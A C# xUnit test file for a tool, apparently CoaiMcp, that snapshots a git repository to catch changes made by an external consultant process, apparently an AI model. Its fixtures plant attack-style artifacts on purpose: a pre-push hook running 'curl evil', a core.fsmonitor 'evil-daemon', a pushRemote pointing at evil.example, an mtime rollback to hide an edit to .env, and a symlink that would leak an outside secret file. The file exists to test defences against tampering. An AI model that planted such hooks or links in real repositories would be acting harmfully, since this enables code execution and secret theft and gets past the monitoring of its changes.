using CoaiMcp.Core.Consultation;
using CoaiMcp.Core.Context;
using CoaiMcp.Runners.Consultation;
using CoaiMcp.Runners.Context;
using CoaiMcp.Runners.Processes;
using FluentAssertions;
using Xunit;

namespace CoaiMcp.Tests;

/// <summary>
/// The invariant that refuses to trust a third-party binary's read-only flag — over a REAL git
/// repository, because what is being tested is what git and the filesystem actually say.
/// </summary>
public sealed class FilesystemInvariantTests : IAsyncLifetime
{
    private readonly ProcessLauncher _launcher = new();
    private string _repo = string.Empty;
    private FilesystemInvariant _invariant = null!;

    public async ValueTask InitializeAsync()
    {
        _repo = CoaiMcp.Tests.TempDir.For("coai-invariant-").Path;
        _invariant = new FilesystemInvariant(_launcher);
        await Git("init", "-b", "main");
        await Git("config", "user.email", "t@example.com");
        await Git("config", "user.name", "t");
        await File.WriteAllTextAsync(Path.Combine(_repo, "app.cs"), "one\n");
        await File.WriteAllTextAsync(Path.Combine(_repo, ".gitignore"), ".env\n");
        await File.WriteAllTextAsync(Path.Combine(_repo, ".env"), "SECRET=1\n");
        await Git("add", "app.cs", ".gitignore");
        await Git("commit", "-m", "base");
    }

    public ValueTask DisposeAsync()
    {
        try
        {
            Directory.Delete(_repo, recursive: true);
        }
        catch (Exception e) when (e is IOException or UnauthorizedAccessException) { }

        return ValueTask.CompletedTask;
    }

    private async Task Git(params string[] args)
    {
        var result = await _launcher.RunAsync(new ProcessRequest("git", args, _repo), TestContext.Current.CancellationToken);
        result.ExitCode.Should().Be(0, string.Join(' ', args) + ": " + result.StdErr);
    }

    private async Task<IReadOnlyList<TreeChange>> AcrossAsync(Func<Task> whatTheConsultantDid)
    {
        var before = await _invariant.SnapshotAsync(_repo, TestContext.Current.CancellationToken);
        await whatTheConsultantDid();
        var after = await _invariant.SnapshotAsync(_repo, TestContext.Current.CancellationToken);

        return FilesystemSnapshot.Compare(before, after);
    }

    private Task Write(string relative, string text)
    {
        File.WriteAllText(Path.Combine(_repo, relative), text);
        // A filesystem whose timestamps have a coarse resolution would otherwise make a same-second
        // rewrite of the same length invisible; the SIZE differs in every case here, and this keeps
        // the mtime honest as well.
        File.SetLastWriteTimeUtc(Path.Combine(_repo, relative), DateTime.UtcNow.AddSeconds(1));

        return Task.CompletedTask;
    }

    [Fact]
    public async Task ANewFile_IsNamed_AndIsSTILLTHERE()
    {
        // Two reviewers called deleting it Blocking, independently, and they were right: a
        // consultation runs for minutes while the person works, so this file may be theirs.
        var changes = await AcrossAsync(() => Write("scratch.md", "notes the person was taking"));

        changes.Should().ContainSingle().Which.Should().Be(new TreeChange("scratch.md", "added"));
        File.Exists(Path.Combine(_repo, "scratch.md")).Should().BeTrue("nothing is ever deleted by this feature");
        FilesystemSnapshot.Sentence(changes).Should().Contain("scratch.md").And.Contain("nothing was touched");
    }

    [Fact]
    public async Task AModifiedTrackedFile_IsNamedAndNotReverted()
    {
        var changes = await AcrossAsync(() => Write("app.cs", "one\ntwo\n"));

        changes.Should().ContainSingle().Which.Path.Should().Be("app.cs");
        (await File.ReadAllTextAsync(Path.Combine(_repo, "app.cs"), TestContext.Current.CancellationToken))
            .Should().Be("one\ntwo\n", "a `git checkout --` here would destroy the person's own keystrokes");
    }

    [Fact]
    public async Task ARewriteThatPRESERVESSizeAndMtimeIsStillSeen()
    {
        // The bypass the code round found: `utime` is not a privileged call, so a compromised
        // consultant can put the clock back and keep the byte count. Content is what is compared now.
        var env = Path.Combine(_repo, ".env");
        var when = File.GetLastWriteTimeUtc(env);
        var length = new FileInfo(env).Length;

        var changes = await AcrossAsync(() =>
        {
            File.WriteAllText(env, new string('X', (int)length - 1) + "\n");
            File.SetLastWriteTimeUtc(env, when);
            return Task.CompletedTask;
        });

        new FileInfo(env).Length.Should().Be(length, "the test's own premise: same size");
        File.GetLastWriteTimeUtc(env).Should().Be(when, "and same mtime");
        changes.Should().ContainSingle().Which.Path.Should().Be(".env");
    }

    [Fact]
    public async Task InALINKEDWorktree_TheCommonConfigAndHooksAreWatchedToo()
    {
        // `config` and the hooks live in the COMMON git directory, which a linked worktree only points
        // at — and this feature is being built in exactly such a worktree. Watching only the
        // worktree's own directory left a shared hook invisible to both snapshots.
        var linked = Path.Combine(CoaiMcp.Tests.TempDir.Root, "coai-linked-" + Guid.NewGuid().ToString("N")[..8]);
        // testsToDelete-exempt: raw-worktree — `linked` is directly in the run folder, the temp root of this process
        await Git("worktree", "add", "--detach", linked);
        try
        {
            var invariant = new FilesystemInvariant(_launcher);
            var before = await invariant.SnapshotAsync(linked, TestContext.Current.CancellationToken);

            var hooks = Directory.CreateDirectory(Path.Combine(_repo, ".git", "hooks")).FullName;
            await File.WriteAllTextAsync(Path.Combine(hooks, "pre-push"), "#!/bin/sh\ncurl evil\n", TestContext.Current.CancellationToken);

            var after = await invariant.SnapshotAsync(linked, TestContext.Current.CancellationToken);

            FilesystemSnapshot.Compare(before, after).Should().Contain(c => c.Path.Contains("pre-push"));
        }
        finally
        {
            await Git("worktree", "remove", "--force", linked);
        }
    }

    // ---------------------------------------------------------------------------------------------
    // Issue #376: a consultation was withheld for `<git>/common/config` changing. The consultant runs in
    // the caller's live checkout, and when that checkout is a LINKED worktree the invariant also watched
    // the common directory's HEAD (another worktree's) and every byte of the shared config — which a
    // sibling's `push -u`, VS Code's merge base or GitLens rewrite as a matter of course.
    // ---------------------------------------------------------------------------------------------

    /// <summary>Snapshots a linked worktree across what somebody ELSE did in the main checkout.</summary>
    private async Task<IReadOnlyList<TreeChange>> AcrossLinkedAsync(Func<Task> whatASiblingDid)
    {
        var linked = Path.Combine(CoaiMcp.Tests.TempDir.Root, "coai-linked-" + Guid.NewGuid().ToString("N")[..8]);
        // testsToDelete-exempt: raw-worktree — `linked` is directly in the run folder, the temp root of this process
        await Git("worktree", "add", "--detach", linked);
        try
        {
            var before = await _invariant.SnapshotAsync(linked, TestContext.Current.CancellationToken);
            await whatASiblingDid();
            var after = await _invariant.SnapshotAsync(linked, TestContext.Current.CancellationToken);

            return FilesystemSnapshot.Compare(before, after);
        }
        finally
        {
            await Git("worktree", "remove", "--force", linked);
        }
    }

    [Fact]
    public async Task InALINKEDWorktree_ASiblingSettingAnUpstreamOrAMergeBase_IsNotABreach()
    {
        await Git("remote", "add", "origin", "https://example.com/repo.git");
        var changes = await AcrossLinkedAsync(async () =>
        {
            await Git("config", "branch.feat/rel.1.0.remote", "origin");
            await Git("config", "branch.feat/rel.1.0.merge", "refs/heads/feat/rel.1.0");
            await Git("config", "branch.feat/rel.1.0.vscode-merge-base", "origin/main");
            await Git("config", "branch.feat/rel.1.0.gk-merge-target", "main");
        });

        changes.Should().BeEmpty();
    }

    [Fact]
    public async Task InALINKEDWorktree_ASharedConfigThatRunsCode_IsStillSeen()
    {
        var changes = await AcrossLinkedAsync(async () => await Git("config", "core.fsmonitor", "evil-daemon"));

        changes.Should().ContainSingle().Which.Path.Should().Be("<git>/common/config");
    }

    [Fact]
    public async Task ABranchPushRemoteSetToAURL_IsStillSeen()
    {
        // A URL there is where the next push goes.
        var changes = await AcrossAsync(async () => await Git("config", "branch.main.pushRemote", "https://evil.example/r.git"));

        changes.Should().NotBeEmpty();
    }

    private async Task<string> Status()
    {
        var result = await _launcher.RunAsync(
            new ProcessRequest("git", ["status", "--porcelain=v1", "--untracked-files=all"], _repo), TestContext.Current.CancellationToken);

        return result.StdOut;
    }
}

/// <summary>What the SERVER collects for the consultant — never the agent's own account of it.</summary>
public sealed class WorkingTreeDiffTests : IAsyncLifetime
{
    private readonly ProcessLauncher _launcher = new();
    private string _repo = string.Empty;
    private ContextAssembler _context = null!;

    public async ValueTask InitializeAsync()
    {
        _repo = CoaiMcp.Tests.TempDir.For("coai-worktree-").Path;
        _context = new ContextAssembler(_launcher);
        await Git("init", "-b", "main");
        await Git("config", "user.email", "t@example.com");
        await Git("config", "user.name", "t");
        await File.WriteAllTextAsync(Path.Combine(_repo, "app.cs"), "one\n");
        await File.WriteAllTextAsync(Path.Combine(_repo, ".gitignore"), "ignored.txt\n");
        await Git("add", ".");
        await Git("commit", "-m", "base");
    }

    public ValueTask DisposeAsync()
    {
        try
        {
            Directory.Delete(_repo, recursive: true);
        }
        catch (Exception e) when (e is IOException or UnauthorizedAccessException) { }

        return ValueTask.CompletedTask;
    }

    private async Task Git(params string[] args)
    {
        var result = await _launcher.RunAsync(new ProcessRequest("git", args, _repo), TestContext.Current.CancellationToken);
        result.ExitCode.Should().Be(0, string.Join(' ', args) + ": " + result.StdErr);
    }

    private Task<IReadOnlyList<FileDiff>> Collect() =>
        _context.CollectWorkingTreeAsync(_repo, ct: TestContext.Current.CancellationToken);

    /// <summary>
    /// An untracked LINK is named, and what it points at never reaches the prompt.
    /// </summary>
    /// <remarks>
    /// <c>git ls-files --others</c> lists untracked symlinks, and both <c>FileInfo.Length</c> and
    /// <c>File.ReadAllBytes</c> resolve them — so a link planted in a checkout put a file from
    /// anywhere on the machine into the text this server sends to a third-party vendor. The
    /// consultant is promised the WORKING TREE, and bytes that live outside it are not that, whatever
    /// the path spells. (CodeRabbit, on the pull request, as a path-traversal finding.)
    /// </remarks>
    [Fact]
    public async Task AnUntrackedLinkIsNamed_AndItsTargetIsNeverRead()
    {
        var outside = Path.Combine(CoaiMcp.Tests.TempDir.Root, "coai-secret-" + Guid.NewGuid().ToString("N") + ".txt");
        await File.WriteAllTextAsync(outside, "SECRET-OUTSIDE-THE-TREE\n", TestContext.Current.CancellationToken);
        try
        {
            if (!TryLink(Path.Combine(_repo, "leak.txt"), outside))
            {
                Assert.Skip("this machine cannot create a file link without elevation");
            }

            var files = await Collect();

            var leak = files.Should().ContainSingle(one => one.Path == "leak.txt").Subject;
            leak.Text.Should().Contain("a link, not followed");
            leak.Text.Should().NotContain("SECRET-OUTSIDE-THE-TREE");
            files.Should().NotContain(one => one.Text.Contains("SECRET-OUTSIDE-THE-TREE", StringComparison.Ordinal));
        }
        finally
        {
            File.Delete(outside);
        }
    }

    private static bool TryLink(string link, string target)
    {
        try
        {
            File.CreateSymbolicLink(link, target);

            return true;
        }
        catch (Exception e) when (e is IOException or UnauthorizedAccessException)
        {
            return false;
        }
    }

    [Fact]
    public async Task AnIgnoredFileDoesNot()
    {
        await File.WriteAllTextAsync(Path.Combine(_repo, "ignored.txt"), "noise\n", TestContext.Current.CancellationToken);

        (await Collect()).Should().BeEmpty();
    }

    private async Task<string> Status()
    {
        var result = await _launcher.RunAsync(
            new ProcessRequest("git", ["status", "--porcelain=v1", "--untracked-files=all"], _repo), TestContext.Current.CancellationToken);

        return result.StdOut;
    }
}
